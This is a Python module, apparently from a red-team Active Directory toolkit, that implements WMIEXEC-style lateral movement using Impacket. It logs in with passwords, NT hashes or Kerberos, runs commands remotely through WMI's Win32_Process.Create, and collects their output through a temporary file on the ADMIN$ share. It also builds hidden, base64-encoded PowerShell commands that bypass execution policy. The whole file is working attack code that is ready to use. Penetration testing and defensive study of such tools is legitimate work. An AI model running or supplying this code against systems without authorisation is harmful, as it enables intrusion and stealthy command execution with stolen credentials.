"""WMIEXEC-style command execution (lateral.wmiexec, DESIGN.md §9 P2
"lateral movement v1"). Runs one command via WMI's Win32_Process.Create
over DCOM — no service creation, so it's quieter than smbexec/psexec and
runs as the authenticated user rather than SYSTEM (the same tradeoff
Impacket's own wmiexec.py documents). Output is captured with the same
share-redirection trick smbexec.py uses: the remote command's stdout/stderr
are redirected into a file on an admin share (default ADMIN$), read back
over a plain SMB connection, then deleted.
"""
from __future__ import annotations

import time
from base64 import b64encode
from dataclasses import dataclass
from typing import Optional

from froot.domains.ad.proto.auth import AuthContext

try:
    from impacket.dcerpc.v5.dcom import wmi
    from impacket.dcerpc.v5.dcomrt import DCOMConnection
    from impacket.dcerpc.v5.dtypes import NULL
    from impacket.smbconnection import SMBConnection
except ImportError:  # pragma: no cover - exercised only when impacket is absent
    wmi = None
    DCOMConnection = None
    NULL = None
    SMBConnection = None


class WmiexecError(Exception):
    pass


@dataclass
class ExecResult:
    output: str


class WmiexecClient:
    def __init__(self, target: str, auth: AuthContext, *, share: str = "ADMIN$") -> None:
        if DCOMConnection is None:
            raise WmiexecError("the 'impacket' package is required for exec support — pip install impacket")
        self.target = target
        self.auth = auth
        self.share = share
        self._dcom = None
        self._win32_process = None
        self._smb: Optional["SMBConnection"] = None
        self._pwd = "C:\\"

    def connect(self) -> "WmiexecClient":
        host = self.auth.dc_ip or self.target

        self._smb = SMBConnection(host, host)
        if self.auth.use_kerberos:
            self._smb.kerberosLogin(
                self.auth.username, self.auth.password or "", self.auth.domain,
                self.auth.lm_hash, self.auth.nt_hash_only, self.auth.aes_key or "", kdcHost=self.auth.dc_ip,
            )
        elif self.auth.nt_hash:
            self._smb.login(
                self.auth.username, "", self.auth.domain,
                lmhash=self.auth.lm_hash, nthash=self.auth.nt_hash_only,
            )
        else:
            self._smb.login(self.auth.username, self.auth.password or "", self.auth.domain)

        self._dcom = DCOMConnection(
            host, self.auth.username, self.auth.password or "", self.auth.domain,
            self.auth.lm_hash, self.auth.nt_hash_only, self.auth.aes_key or "",
            oxidResolver=True, doKerberos=self.auth.use_kerberos, kdcHost=self.auth.dc_ip,
        )
        try:
            iface = self._dcom.CoCreateInstanceEx(wmi.CLSID_WbemLevel1Login, wmi.IID_IWbemLevel1Login)
            login = wmi.IWbemLevel1Login(iface)
            services = login.NTLMLogin("//./root/cimv2", NULL, NULL)
            login.RemRelease()
            self._win32_process, _ = services.GetObject("Win32_Process")
        except Exception as exc:
            raise WmiexecError(f"WMI/DCOM login failed: {exc}") from exc
        return self

    def exec(self, command: str, shell_type: str = "cmd") -> ExecResult:
        if self._win32_process is None:
            raise WmiexecError("not connected — call connect() first")

        if shell_type == "powershell":
            data = '$ProgressPreference="SilentlyContinue";' + command
            data = "powershell.exe -NoP -NoL -sta -NonI -W Hidden -Exec Bypass -Enc " + b64encode(
                data.encode("utf-16le")
            ).decode()
        else:
            data = "cmd.exe /Q /c " + command

        output_name = "\\__" + str(time.time())[:9].replace(".", "")
        full_command = data + f" 1> \\\\127.0.0.1\\{self.share}{output_name} 2>&1"

        try:
            self._win32_process.Create(full_command, self._pwd, None)
        except Exception as exc:
            raise WmiexecError(f"Win32_Process.Create failed: {exc}") from exc

        output = self._read_output(output_name)
        return ExecResult(output=output)

    def _read_output(self, output_name: str) -> str:
        chunks: list[bytes] = []
        tries = 10
        while tries > 0:
            try:
                self._smb.getFile(self.share, output_name, chunks.append)
                break
            except Exception as exc:
                if "SHARING" in str(exc).upper():
                    time.sleep(1)
                    tries -= 1
                    continue
                raise WmiexecError(f"could not read command output: {exc}") from exc
        else:
            raise WmiexecError("timed out waiting for command output")
        try:
            self._smb.deleteFile(self.share, output_name)
        except Exception:
            pass
        return b"".join(chunks).decode(errors="replace")

    def close(self) -> None:
        if self._smb is not None:
            try:
                self._smb.logoff()
            except Exception:
                pass
        if self._dcom is not None:
            try:
                self._dcom.disconnect()
            except Exception:
                pass
